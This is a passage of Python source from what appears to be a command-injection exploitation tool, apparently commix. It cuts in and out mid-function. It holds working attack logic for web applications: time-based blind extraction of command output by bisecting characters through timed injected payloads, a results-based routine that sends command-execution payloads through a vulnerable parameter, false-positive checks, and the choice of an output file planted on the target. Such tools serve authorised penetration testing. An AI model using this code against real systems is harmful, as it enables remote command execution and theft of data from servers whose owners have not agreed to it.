    # before any interrupt-triggered exit.
    def _save_progress():
      if menu.options.ignore_session:
        return
      resolved = dict((pos, ordinal) for pos, ordinal in results_by_position.items()
                      if ordinal is not None and ordinal != UNRESOLVED_POSITION)
      if len(resolved) >= len(positions) and not settings.INCOMPLETE_OUTPUT:
        value = _as_written(checks.decoded_byte_output("".join(chr(resolved[pos]) for pos in positions)))
      else:
        # Recorded against the measured length: every position this run was willing to read can be
        # resolved and the output still be the shorter part of a longer one.
        pairs = ",".join(str(pos) + "=" + str(ordinal) for pos, ordinal in sorted(resolved.items()))
        value = settings.PARTIAL_VALUE_MARKER + str(full_output_length) + ":" + pairs
      session_handler.store_cmd(url, cmd, value, vuln_parameter)

    # A quit answered here ends the run at once, so what has been read is kept before the question, as the threaded path keeps it.
    def _interrupted():
      _save_progress()
      checks.handle_exploitation_interrupt(filename, url)

    # Whether the first byte's reading can be put to the test, against a byte that is known.
    testable = technique == settings.INJECTION_TECHNIQUE.TIME_BASED and checks.ordinal_readable_through_od(interpreter)

    def _reading_changed():
      def _is_the_byte(command, ordinal):
        payload = payloads.get_char(separator, command, 1, ordinal, timesec, http_request_method, operator="-eq")
        settings.USER_APPLIED_CMD = cmd
        exec_time = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)[0]
        return checks.time_related_shell(exec_time, timesec)
      return checks.ordinal_reading_changed(_is_the_byte)

    # Resolve one character of the output, by halving the range its value lies in.
    def _bisect_once(num_of_chars, char_pool):
      nonlocal timesec
      # Binary search over the character's ordinal value.
      min_ord = min(char_pool)
      max_ord = max(char_pool)
      conn_error_flag = False

      # Whether the target waits when asked if this character is at or below a value.
      def _char_delayed(candidate, operator="-le"):
        nonlocal conn_error_flag
        with timesec_lock:
          local_timesec = timesec
        payload = payloads.get_char(separator, cmd, num_of_chars, candidate, local_timesec, http_request_method, operator=operator) if technique == settings.INJECTION_TECHNIQUE.TIME_BASED else payloads.get_char(separator, OUTPUT_TEXTFILE, num_of_chars, candidate, local_timesec, http_request_method, operator=operator)
        exec_time = 0
        errors_before = settings.VISIBLE_CONNECTION_ERRORS
        for attempt in range(5):
          before = stability.requests_sent()
          exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
          if not stability.request_was_retried(before):
            break
        if settings.VISIBLE_CONNECTION_ERRORS != errors_before:
          conn_error_flag = True
        decision = checks.time_related_shell(exec_time, local_timesec)
        if not decision:
          checks.record_probe_response_time(exec_time)
        else:
          lower_limit = checks.current_delay_threshold(local_timesec)
          if lower_limit is not None:
            _adjust_time_delay(exec_time, lower_limit)
        return decision

      # The halving itself, over the ordinals the character can still be.
      def _bisect_chars(force_full=False):
        lo = floor = settings.LOWEST_BYTE if checks.char_pool_expands() else min_ord - 1
        hi = max_ord
        # Confirm the fast path twice; threaded mode re-raises so only the main thread prompts.
        while True:
          try:
            if _char_delayed(hi) and _char_delayed(hi):
              """
              And ask something no byte can be. A target answering late to everything agrees to this
              shortcut for every position, and the equality check that follows agrees too, being
              just as saturated - so the whole output resolves to the pool's last character. A
              control that comes back delayed says the timing, not the byte, is doing the talking.

              One above the pool is no such control: the pool stops at the last printable character
              and a byte is free to carry on past it, so a target reading one answers that question
              honestly and used to be thrown away for it.
              """
              if _char_delayed(settings.HIGHEST_BYTE + 1):
                return None, True
              if not _char_delayed(hi + 1):
                return hi, True
              """
              Above everything the pool holds, so the rest of the range a byte can be is asked about
              too - the halving below only ever looks inside the pool, and the heuristics before it
              only at characters already seen. Paid for by the positions that need it, and not at
              all by a pool the user wrote out, where a byte outside it was not asked for.
              """
              if not checks.char_pool_expands():
                return None, True
              low_delayed, high_undelayed = hi + 1, settings.HIGHEST_BYTE + 1
              while high_undelayed - low_delayed > 1:
                try:
                  mid = (low_delayed + high_undelayed) // 2
                  if _char_delayed(mid):
                    low_delayed = mid
                  else:
                    high_undelayed = mid
                except KeyboardInterrupt:
                  if threaded:
                    raise
                  _interrupted()
              return low_delayed, True
            break
          except KeyboardInterrupt:
            if threaded:
              raise
            _interrupted()

        if not force_full:
          with observed_chars_lock:
            top_candidates = sorted(char_frequency, key=char_frequency.get, reverse=True)[:settings.FREQUENCY_PROBE_TOP_K]
          saturated = False
          for candidate in top_candidates:
            while True:
              try:
                if _char_delayed(candidate, operator="-eq"):
                  # Reject a saturated oracle: a value that cannot match must come back undelayed.
                  if not (threaded or settings.JITTER_SEEN):
                    return candidate, False
                  control = candidate + 1 if candidate < max(char_pool) else min(char_pool)
                  if not _char_delayed(control, operator="-eq"):
                    return candidate, False
                  saturated = True
                break
              except KeyboardInterrupt:
                if threaded:
                  raise
                _interrupted()
            if saturated:
              break

          with observed_chars_lock:
            eligible = (observed_count[0] >= settings.NARROWING_MIN_OBSERVED
                        and len(observed_chars) <= settings.NARROWING_MAX_SET_SIZE)
            narrowed = sorted(observed_chars) if eligible else None
          if narrowed:
            # Binary-search the narrowed set by index; keep hi as an exclusive sentinel.
            nlo, nhi = -1, len(narrowed)
            while nhi - nlo > 1:
              try:
                nmid = (nlo + nhi) // 2
                if _char_delayed(narrowed[nmid]):
                  nlo = nmid
                else:
                  nhi = nmid
              except KeyboardInterrupt:
                if threaded:
                  raise
                _interrupted()
            if nlo >= 0:
              # The value may be outside this set; boundary validation catches and escalates misses.
              return narrowed[nlo], False

        while hi - lo > 1:
          try:
            mid = (lo + hi) // 2
            if _char_delayed(mid):
              lo = mid
            else:
              hi = mid
          except KeyboardInterrupt:
            if threaded:
              raise
            _interrupted()
        return (lo, True) if lo > floor else (None, True)

      ascii_char, from_full_range = _bisect_chars()
      if testable and num_of_chars == 1 and checks.ordinal_in_doubt(ascii_char) and _reading_changed():
        ascii_char, from_full_range = _bisect_chars()

      """
      A position that produced no delay anywhere is the case the escalation below exists for: the
      delay may be too short for this target, or the threshold too high to notice it. Answered with
      nothing and left out of that loop, it got no second chance at all, while a position that
      answered wrongly got fifteen.
      """
      if ascii_char is None and settings.ADJUST_TIME_DELAY_CHOICE is not False:
        undelayed_retries = 0
        before_escalation = timesec
        while ascii_char is None and undelayed_retries < settings.MAX_LENGTH_REVALIDATIONS:
          undelayed_retries += 1
          settings.JITTER_SEEN = True
          settings.ADJUST_TIME_DELAY_DISABLED = True
          with timesec_lock:
            timesec = settings.CALIBRATED_TIMESEC = _escalated_delay(timesec)
            new_timesec = timesec
          warn_msg = "No delayed answer for this character. Increasing time delay to "
          warn_msg += str(new_timesec) + " second" + ("s" if new_timesec > 1 else "") + "."
          settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
          try:
            ascii_char, from_full_range = _bisect_chars(force_full=True)
          except KeyboardInterrupt:
            if threaded:
              raise
            _interrupted()
        if ascii_char is None:
          conn_error_flag = True
          with timesec_lock:
            timesec = settings.CALIBRATED_TIMESEC = before_escalation

      if ascii_char is not None:
        # Re-probe with equality before accepting - one request when clean,
        # best-of-3 once jitter is seen.
        def _validate_char_boundary(candidate):
          if settings.JITTER_SEEN:
            votes = [_char_delayed(candidate, operator="-eq") for _ in range(3)]
            return votes.count(True) >= 2
          return _char_delayed(candidate, operator="-eq")

        revalidations = 0
        """
        The delay this character started with, to go back to once it has had its attempts.

        Raising it is how a position that answered unreliably is asked again, and it is that
        position's business alone: left standing, the first bad character sets the pace every one
        after it is read at, and on a target that wobbles once the run never comes back down.
        """
        with timesec_lock:
          original_timesec = timesec
        while True:
          try:
            validated = _validate_char_boundary(ascii_char)
          except KeyboardInterrupt:
            if threaded:
              raise
            _interrupted()
            continue
          if validated:
            break
          if not from_full_range:
            # Re-search the full range before treating a narrowed-set miss as timing noise.
            ascii_char, from_full_range = _bisect_chars(force_full=True)
            if ascii_char is None:
              conn_error_flag = True
              break
            continue
          was_jittery = settings.JITTER_SEEN
          settings.JITTER_SEEN = True
          settings.ADJUST_TIME_DELAY_DISABLED = True
          max_revalidations = settings.MAX_LENGTH_REVALIDATIONS * (3 if was_jittery else 1)
          if revalidations >= max_revalidations:
            conn_error_flag = True
            # Put back unconditionally: the delay was raised for this character, and leaving it
            # raised because another character raised it too is how one bad position sets the
            # pace for everything after it.
            with timesec_lock:
              timesec = settings.CALIBRATED_TIMESEC = original_timesec
            break
          revalidations += 1
          settings.print_data_to_stdout(settings.print_error_msg("Invalid character detected. Retrying."))
          if settings.ADJUST_TIME_DELAY_CHOICE is not False:
            with timesec_lock:
              timesec = settings.CALIBRATED_TIMESEC = _escalated_delay(timesec)
              new_timesec = timesec
            warn_msg = "Increasing time delay to " + str(new_timesec) + " second" + ("s" if new_timesec > 1 else "") + "."
            settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
          ascii_char, from_full_range = _bisect_chars(force_full=True)
          if ascii_char is None:
            conn_error_flag = True
            break
        _note_validation_result(revalidations > 0)

      if ascii_char is not None:
        with observed_chars_lock:
          observed_chars.add(ascii_char)
          observed_count[0] += 1
          char_frequency[ascii_char] = char_frequency.get(ascii_char, 0) + 1

      return ascii_char, conn_error_flag

    # Resolve the character at one position, on whichever shell the run is speaking.
    def _extract_position(num_of_chars):
      nonlocal timesec
      # Chosen by how long the output is, which is what the pool is picked on - not by which of its
      # characters is being read, which is what this position is. Asked with the position, the first
      # character of every output was read against the single-character pool, and that one leaves
      # out the tab and the newline: an output beginning with either could not be resolved at all,
      # after every escalation the position is allowed had been spent on it.
      char_pool = checks.generate_char_pool(output_length)

      if interpreter:
        # Alternative shells are still experimental.
        target = cmd if technique == settings.INJECTION_TECHNIQUE.TIME_BASED else OUTPUT_TEXTFILE

        # Whether the target waits, asked through an interpreter of its own.
        def _delayed(candidate, operator, local_timesec):
          payload = payloads.get_char_alter_interpreter(separator, target, num_of_chars, candidate, local_timesec, http_request_method, operator=operator)
          exec_time, _, _, _, _ = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
          return checks.time_related_shell(exec_time, local_timesec)

        # The halving itself, over the ordinals the character can still be.
        def _bisect(local_timesec):
          return resolved_ordinal(lambda candidate: _delayed(candidate, "-le", local_timesec),
                                  char_pool, expands=checks.char_pool_expands())

        # Whether an ordinal is the answer: it must hold, and the next one up must not.
        #
        # The halving asks whether the byte is at least some ordinal, so one above everything the
        # pool holds answers yes to all of them and the search climbs to the pool's own last
        # character. Nothing above it is ever asked about, so that answer would be taken for the
        # byte's own - which is why the top of the pool is the one candidate checked from above as
        # well, in the range a byte can still be rather than only the range the pool covers.
        def _boundary_holds(candidate, local_timesec):
          if not _delayed(candidate, "-le", local_timesec):
            return False
          if candidate + 1 <= settings.HIGHEST_BYTE and _delayed(candidate + 1, "-le", local_timesec):
            return False
          return True

        # Ask again where the target's timing has been unsteady, and take the majority answer.
        def _validate(candidate, local_timesec):
          if settings.JITTER_SEEN:
            votes = [_boundary_holds(candidate, local_timesec) for _ in range(3)]
            holds = votes.count(True) >= 2
          else:
            holds = _boundary_holds(candidate, local_timesec) and _boundary_holds(candidate, local_timesec)
          return holds and _delayed(candidate, "-eq", local_timesec)

        revalidations = 0
        original_timesec = timesec
        candidate = _bisect(timesec)
        while True:
          try:
            validated = candidate is not None and _validate(candidate, timesec)
          except KeyboardInterrupt:
            _interrupted()
            continue
          if validated:
            return num_of_chars, candidate, False
          was_jittery = settings.JITTER_SEEN
          settings.JITTER_SEEN = True
          settings.ADJUST_TIME_DELAY_DISABLED = True
          max_revalidations = settings.MAX_LENGTH_REVALIDATIONS * (3 if was_jittery else 1)
          if revalidations >= max_revalidations:
            with timesec_lock:
              timesec = settings.CALIBRATED_TIMESEC = original_timesec
            return num_of_chars, None, True
          revalidations += 1
          settings.print_data_to_stdout(settings.print_error_msg("Invalid character detected. Retrying."))
          if settings.ADJUST_TIME_DELAY_CHOICE is not False:
            with timesec_lock:
              timesec = settings.CALIBRATED_TIMESEC = _escalated_delay(timesec)
          candidate = _bisect(timesec)

      # One bisection per position - the corruption check below catches systematic bias instead.
      ascii_char, conn_error_flag = _bisect_once(num_of_chars, char_pool)
      return num_of_chars, ascii_char, conn_error_flag

    positions = list(range(1, int(num_of_chars)))
    _load_partial_progress()
    positions_to_extract = [pos for pos in positions if pos not in results_by_position]
    conn_error_positions = set()
    # Asked once already in do_time_related_process(), before this ever runs.
    threaded = retrieval_concurrency() > 1
    # Asked beforehand where the bytes are read together, since they are all read the one way.
    if threaded and testable:
      _reading_changed()
      testable = False
    if not threaded:
      remaining = positions_to_extract
      while remaining:
        try:
          for pos in remaining:
            _, ascii_char, conn_error_flag = _extract_position(pos)
            if ascii_char is None:
              failed_positions.add(pos)
            results_by_position[pos] = UNRESOLVED_POSITION if ascii_char is None else ascii_char
            if conn_error_flag:
              conn_error_positions.add(pos)
            _print_progress()
          remaining = []
        except SystemExit:
          _save_progress()
          raise
        except KeyboardInterrupt:
          # Defensive fallback - should already be absorbed inside _bisect_once()/_bisect_chars().
          _save_progress()
          checks.handle_exploitation_interrupt(filename, url)
          remaining = [pos for pos in positions_to_extract if results_by_position.get(pos) is None]
    else:
      # Extract positions concurrently - never more workers than positions to fill.
      remaining = positions_to_extract

      # One position's answer, as a worker handed it back.
      def _take_result(future):
        pos, ascii_char, conn_error_flag = future.result()
        if ascii_char is None:
          failed_positions.add(pos)
        results_by_position[pos] = UNRESOLVED_POSITION if ascii_char is None else ascii_char
        if conn_error_flag:
          conn_error_positions.add(pos)

      while remaining:
        num_workers = min(settings.THREADS, len(remaining)) or 1
        executor = concurrent.futures.ThreadPoolExecutor(max_workers=num_workers)
        futures = {}
        try:
          # Filled one by one, so an interrupt while they are being queued still finds what was.
          for pos in remaining:
            futures[executor.submit(_extract_position, pos)] = pos
          for future in concurrent.futures.as_completed(futures):
            _take_result(future)
            _print_progress()
        except SystemExit as exc:
          _save_progress()
          _abort_executor(executor, exc, futures)
        except KeyboardInterrupt:
          # wait=True lets in-flight workers finish, so nothing races the retry below.
          _stop_executor(executor, futures, wait=True)
          # And what they finished while it waited is kept, not only what the loop had taken before the interrupt.
          for future in futures:
            if future.done() and not future.cancelled() and future.exception() is None and futures[future] not in results_by_position:
              _take_result(future)
          _save_progress()
          checks.handle_exploitation_interrupt(filename, url)
          remaining = [pos for pos in positions_to_extract if results_by_position.get(pos) is None]
        else:
          executor.shutdown(wait=True)
          remaining = []

    # A position that returned no delay is usually a transient miss - a lagging response, or one
    # worker's request read as another's - so each one is asked again, alone, whether or not the
    # first pass was threaded. Every position failing is a systematic failure instead, and asking
    # the same oracle twice would only spend the requests again.
    if failed_positions and len(failed_positions) < len(positions):
      retry_positions = sorted(failed_positions)
      info_msg = "Re-attempting " + str(len(retry_positions)) + " character"
      info_msg += "s"[len(retry_positions) == 1:] + " that returned no delay."
      settings.print_data_to_stdout(settings.END_LINE.LF + settings.print_info_msg(info_msg))
      for pos in retry_positions:
        try:
          _, ascii_char, conn_error_flag = _extract_position(pos)
        except SystemExit:
          _save_progress()
          raise
        except KeyboardInterrupt:
          _save_progress()
          checks.handle_exploitation_interrupt(filename, url)
          break
        if ascii_char is None:
          continue
        failed_positions.discard(pos)
        conn_error_positions.discard(pos)
        results_by_position[pos] = ascii_char
        _print_progress()

    # Assemble in position order. A position that stayed unresolved is marked rather than dropped:
    # a silently shorter output is indistinguishable from a real value.
    for pos in positions:
      ascii_char = results_by_position.get(pos)
      if ascii_char == UNRESOLVED_POSITION:
        output.append(settings.UNRESOLVED_CHAR)
      elif ascii_char is not None:
        output.append(chr(ascii_char))

    boundary_char = chr(max(settings.CHAR_POOL_MULTI))
    # One of them is a character the output is entitled to - a backup name, a home path. What this
    # looks for is an oracle agreeing to everything, which resolves most of the positions to it, and
    # resolving every one of them the control above already refuses outright.
    if output.count(boundary_char) > max(1, len(output) // 2) or conn_error_positions or lagging_detected:
      if threaded:
        warn_msg = "Concurrent (threaded) requests overloading the target may have corrupted the extracted data. Consider re-running with '--threads=1' to confirm it."
      else:
        warn_msg = "Connection instability with the target may have corrupted the extracted data. Consider re-running to confirm it."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

    if failed_positions:
      settings.INCOMPLETE_OUTPUT = True
      warn_msg = str(len(failed_positions)) + " of " + str(len(positions)) + " character"
      warn_msg += "s"[len(positions) == 1:] + " could not be extracted (no delay was ever observed for "
      warn_msg += ("them" if len(failed_positions) != 1 else "it") + ", on a second attempt either) - "
      warn_msg += ("they are" if len(failed_positions) != 1 else "it is") + " marked '"
      warn_msg += settings.UNRESOLVED_CHAR + "' in the retrieved output below."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

    check_end  = time.time()
    check_exec_time = int(check_end - check_start)
    # An output of spaces alone is what the command printed: a position that was not read is marked, never a space.
    output = _as_written(checks.decoded_byte_output("".join(str(p) for p in output)))

  else:
    check_start = 0
    check_exec_time = 0
    output = ""

  return check_exec_time, output

"""
The main results-based command injection exploitation.
"""
def results_based_injection(separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter, filename, technique):

  # Send one payload and hand back what the target answered.
  def check_injection(separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique):
    if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED or technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
      from src.core.techniques.results_based import rb_payloads as payloads
    elif technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
      from src.core.eval.payloads import classic as payloads
    else:
      payloads = checks.file_based_payloads()

    if interpreter:
      if technique != settings.INJECTION_TECHNIQUE.FILE_BASED and technique != settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
        payload = payloads.cmd_execution_alter_interpreter(separator, TAG, cmd)
      else:
        payload = payloads.cmd_execution_alter_interpreter(separator, cmd, OUTPUT_TEXTFILE)
    else:
      if technique != settings.INJECTION_TECHNIQUE.FILE_BASED and technique != settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
        payload = payloads.cmd_execution(separator, TAG, cmd)
      else:
        payload = payloads.cmd_execution(separator, cmd, OUTPUT_TEXTFILE)
        # Chained the way the rest of the tempfile-based payloads are, so it runs whatever the command before it answered.
        if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED and separator == "||" and settings.TARGET_OS != settings.OS.WINDOWS and payload.startswith(separator):
          payload = payload[1:]
    if settings.VERBOSITY_LEVEL != 0:
      shown_cmd = cmd
      if technique == settings.INJECTION_TECHNIQUE.FILE_BASED or technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED:
        payload_msg = payload
        if settings.COMMENT in payload_msg:
          payload_msg = payload_msg.split(settings.COMMENT)[0].strip()
        if settings.COMMENT in cmd:  
          shown_cmd = cmd.split(settings.COMMENT)[0].strip()
      # The trace of what is actually being run, which for an internal command is the only word of
      # it - but a command the user asked for on the command line has just been named already. The
      # technique is named with the first of them because it need not be the one the command is
      # being run for: a file-based technique is set up by asking the target where to write, and
      # that question goes out through the results-based one where this target answered it, which
      # is the whole of why that one alone is called usable. Said once and not again: what it
      # explains holds for every internal command after it, and repeating it says nothing new.
      if shown_cmd != menu.options.os_cmd:
        debug_msg = "Executing the '" + shown_cmd + "' command"
        if not settings.TECHNIQUE_NAMED_IN_TRACE:
          settings.TECHNIQUE_NAMED_IN_TRACE = True
          usable = "usable " if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED else ""
          debug_msg += " through the " + usable + technique
        debug_msg += "."
        settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    response, vuln_parameter, payload, prefix, suffix = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
    return response

  # The command is written into the output file, so a deletion an earlier run recorded no longer holds.
  session_handler.mark_file_written(url, technique, vuln_parameter, http_request_method)
  # A command naming the output file itself is the one deleting it.
  if technique == settings.INJECTION_TECHNIQUE.FILE_BASED and OUTPUT_TEXTFILE not in cmd:
    mark_output_file(separator, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, interpreter)
  response = check_injection(separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique)
  
  if technique == settings.INJECTION_TECHNIQUE.RESULTS_BASED or technique == settings.INJECTION_TECHNIQUE.DYNAMIC_CODE:
    tries = 0
    # A request that keeps failing outright is not the file-based technique's boundary budget, so
    # it does not wait on '--failed-tries' being settled to know how many times to try again.
    max_tries = int(menu.options.failed_tries or settings.MAX_RETRIES) / 2
    while not response:
      if tries < max_tries:
        response = check_injection(separator, TAG, cmd, prefix, suffix, whitespace, http_request_method, url, vuln_parameter, interpreter, filename, technique)
        tries = tries + 1
      else:
        err_msg = "Something went wrong. The request has failed (" + str(tries) + ") times in a row."
        settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
        raise SystemExit(settings.EXIT_FAILURE)

  return response


"""
False-positive check and evaluation.
"""
def false_positive_check(separator, TAG, cmd, prefix, suffix, whitespace, timesec, http_request_method, url, vuln_parameter, OUTPUT_TEXTFILE, randvcalc, interpreter, exec_time, url_time_response, false_positive_warning, technique, retry_attempt=None, retry_total=None, silent=False, show_dots=None):

  payloads = execution.select_payloads_module(technique)

  # silent=True skips the detection-phase chatter for a resume re-verify.
  if not silent:
    checks.check_for_false_positive_result(false_positive_warning)

  # Whether to print one '.' per request below - tied to 'silent' unless the caller asks for the
  # dots on their own, the way a caller with its own "please wait..." line does: its own progress,
  # not the per-technique chatter 'silent' is there to drop.
  if show_dots is None:
    show_dots = not silent

  # Varying the sleep time.
  if false_positive_warning:
    timesec = timesec + random.randint(3, 5)

  # Verify the oracle with known logical properties; any failed relationship invalidates the round.
  if not interpreter:
    a, c, b = sorted(random.sample(range(1, 50), 3))
    # End on a must-delay check; the caller re-validates the final exec_time.
    # Only when boolean-based never already proved the point - just in case the backend hasn't
    # properly recovered from an earlier delayed request; boolean-based ran no such delay, so a
    # confirmation resting on it alone has nothing to let settle.
    settle = not settings.BOOLEAN_BASED_STATE
    if settings.TARGET_OS == settings.OS.WINDOWS:
      litmus_checks = [
        (payloads.windows_condition_check(separator, str(a) + "-" + str(a), 0, timesec), True),
      ]
      if settle:
        litmus_checks.append((payloads.windows_condition_check(separator, str(a) + "-" + str(c), 0, timesec), None))  # discarded - lets the backend settle after any earlier delay
      litmus_checks += [
        (payloads.windows_condition_check(separator, str(a) + "-" + str(b), 0, timesec), False),
        (payloads.windows_condition_check(separator, str(b) + "-" + str(c), 0, timesec), False),
        (payloads.windows_condition_check(separator, "1-1", 999999, timesec), False),  # deliberate mismatch
        (payloads.windows_condition_check(separator, str(c) + "-" + str(c), 0, timesec), True),
      ]
    else:
      litmus_checks = [
        (payloads.condition_check(separator, str(a) + " -eq " + str(a), timesec, http_request_method), True),
      ]
      if settle:
        litmus_checks.append((payloads.condition_check(separator, str(a) + " -eq " + str(c), timesec, http_request_method), None))  # discarded - lets the backend settle after any earlier delay
      litmus_checks += [
        (payloads.condition_check(separator, str(a) + " -eq " + str(b), timesec, http_request_method), False),
        (payloads.condition_check(separator, str(b) + " -eq " + str(c), timesec, http_request_method), False),
      ]
      """
      An expression the shell cannot evaluate is a control only where the gating skips on error.

      A malformed '[' exits 2, and these separators reach their delay through '||', which runs on
      any non-zero status - so the control would delay by construction, and condemn as a false
      positive every point it was meant to confirm.
      """
      if separator not in (settings.PIPE_SEPARATOR, "||"):
        litmus_checks.append((payloads.condition_check(separator, str(b) + settings.SINGLE_WHITESPACE + str(c), timesec, http_request_method), False))  # not a valid test expression
      # Ends on a must-delay check; the caller re-validates the final exec_time.
      litmus_checks.append((payloads.condition_check(separator, str(c) + " -eq " + str(c), timesec, http_request_method), True))
    verified = True
    for payload, expect in litmus_checks:
      if payload is None:
        verified = False
        break
      if show_dots and settings.VERBOSITY_LEVEL == 0:
        settings.print_data_to_stdout(".")
      before = stability.requests_sent()
      exec_time, vuln_parameter, _, prefix, suffix = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
      if stability.request_was_retried(before):
        verified = False
        break
      delayed = checks.time_related_shell(exec_time, timesec)
      if not delayed:
        checks.record_probe_response_time(exec_time)
      if expect is not None and delayed != expect:
        verified = False
        break

    if verified:
      if not silent and settings.VERBOSITY_LEVEL == 0:
        settings.print_data_to_stdout(" (done)")
      return exec_time, str(randvcalc)
    else:
      if not silent:
        checks.unexploitable_point(retry_attempt, retry_total)
      return exec_time, ""

  # Only the interpreter path reaches here - the check above answers for every other one, and its
  # oracle is an exact match rather than the logical relationships used there.
  if settings.TARGET_OS == settings.OS.WINDOWS:
    cmd, previous_cmd = execution.windows_transform_cmd(cmd, technique, interpreter)

  output_length = 1
  if show_dots and settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(".")
  if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
    payload = payloads.cmd_execution_alter_interpreter(separator, cmd, output_length, timesec, http_request_method)
  else:
    payload = payloads.cmd_execution_alter_interpreter(separator, cmd, output_length, OUTPUT_TEXTFILE, timesec, http_request_method)

  # Ask again, and only believe a finding that answers the same way every time.
  def _retry_confirm(payload):
    nonlocal exec_time, vuln_parameter, prefix, suffix
    consecutive_hits = 0
    for attempt in range(settings.FALSE_POSITIVE_RETRIES):
      before = stability.requests_sent()
      exec_time, vuln_parameter, _, prefix, suffix = requests.perform_injection(prefix, suffix, whitespace, payload, vuln_parameter, http_request_method, url)
      if stability.request_was_retried(before):
        continue
      if checks.time_related_shell(exec_time, timesec):
        consecutive_hits += 1
        # Let the backend's own cooldown pass before trusting the next timing read.
        time.sleep(timesec)
        if consecutive_hits >= 2:
          return True
      else:
        consecutive_hits = 0
        checks.record_probe_response_time(exec_time)
    return False

  found_chars = _retry_confirm(payload)

  if found_chars:
    if settings.TARGET_OS == settings.OS.WINDOWS:
      cmd = previous_cmd

    output = []
    # The verified value is in 1-7 (see handler.py's randv1/randv2 ranges), or a single digit under '--skip-calc'.
    for ascii_char in (range(0, 10) if settings.SKIP_CALC else range(1, 8)):
      if show_dots and settings.VERBOSITY_LEVEL == 0:
        settings.print_data_to_stdout(".")
      if technique == settings.INJECTION_TECHNIQUE.TIME_BASED:
        payload = payloads.fp_result_alter_interpreter(separator, cmd, 1, ascii_char, timesec, http_request_method)
      else:
        payload = payloads.fp_result_alter_interpreter(separator, OUTPUT_TEXTFILE, 1, ascii_char, timesec, http_request_method)
      if _retry_confirm(payload):
        output.append(ascii_char)
        break

    output = "".join(str(p) for p in output)

    if str(output) == str(randvcalc):
      if not silent and settings.VERBOSITY_LEVEL == 0:
        settings.print_data_to_stdout(" (done)")
      return exec_time, output
    else:
      if not silent:
        checks.unexploitable_point(retry_attempt, retry_total)
      return exec_time, ""

  else:
    if not silent:
      checks.unexploitable_point(retry_attempt, retry_total)
    return exec_time, ""

"""
Get the command output filename, skipping the prompt when resuming.
"""
def select_output_filename(technique, tmp_path, TAG, prompt=True):
  # Ensure tmp_path is safe to concatenate.
  tmp_path = checks.normalize_target_dir(tmp_path)

  # If a custom filename is already set, handle tmp_path prefix depending on technique
  if settings.CUSTOM_FILENAME:
    name = settings.CUSTOM_FILENAME
    # Taken off as it was put on: the folder of an earlier pass may be another system's.
    for folder in (settings.FILENAME_DIR, tmp_path):
      if folder and name.startswith(folder):
        name = name[len(folder):]
        break
    settings.FILENAME_DIR = tmp_path if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED else ""
    settings.CUSTOM_FILENAME = settings.FILENAME_DIR + name
    return settings.CUSTOM_FILENAME

  # Generate default filename
  OUTPUT_TEXTFILE = TAG + settings.OUTPUT_FILE_EXT

  while prompt:
    message = "Do you want to use a random file ('" + OUTPUT_TEXTFILE 
    message += "') to receive the execution output? [Y/n] "
    procced_option = common.read_input(message, default="Y", check_batch=True)

    if procced_option in settings.CHOICE_YES:
      settings.GENERATED_FILENAME = OUTPUT_TEXTFILE
      break

    elif procced_option in settings.CHOICE_NO:
      message = "Enter a filename to receive the execution output "
      message = common.read_input(message, default=OUTPUT_TEXTFILE, check_batch=True)

      OUTPUT_TEXTFILE = message
      info_msg = "Using '" + OUTPUT_TEXTFILE + "' for execution output."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      break

    elif procced_option in settings.CHOICE_QUIT:
      raise SystemExit()

    else:
      common.invalid_option(procced_option)

  # Prepend tmp_path if needed
  settings.FILENAME_DIR = tmp_path if technique == settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED else ""
  OUTPUT_TEXTFILE = settings.FILENAME_DIR + OUTPUT_TEXTFILE

  settings.CUSTOM_FILENAME = OUTPUT_TEXTFILE
  return OUTPUT_TEXTFILE

"""
Find the URL directory.
"""
def injection_output(url, OUTPUT_TEXTFILE, timesec, technique):

  # The document root the target's own URL implies, where none was given.
  def custom_web_root(url, OUTPUT_TEXTFILE):
    path = _urllib.parse.urlparse(url).path
    if path.endswith('/'):
      # Contract again the url.
      scheme = _urllib.parse.urlparse(url).scheme
      netloc = _urllib.parse.urlparse(url).netloc
      output = scheme + "://" + netloc + path + OUTPUT_TEXTFILE
    else:
      try:
        path_parts = [non_empty for non_empty in path.split('/') if non_empty]
        count = 0
        for part in path_parts:
          count = count + 1
        count = count - 1
        last_param = path_parts[count]
        # Only the last segment of the path is the output file's place - the same text elsewhere in the address is not.
        parsed = _urllib.parse.urlparse(url)
        output = parsed.scheme + "://" + parsed.netloc + path[:path.rfind("/") + 1] + OUTPUT_TEXTFILE
      except IndexError:
        output = url + "/" + OUTPUT_TEXTFILE
    settings.DEFINED_WEBROOT = output
    return output

  if not settings.DEFINED_WEBROOT or settings.MULTI_TARGETS or not settings.RECHECK_FILE_FOR_EXTRACTION:
    if menu.options.web_root:
      scheme = _urllib.parse.urlparse(url).scheme
      netloc = _urllib.parse.urlparse(url).netloc
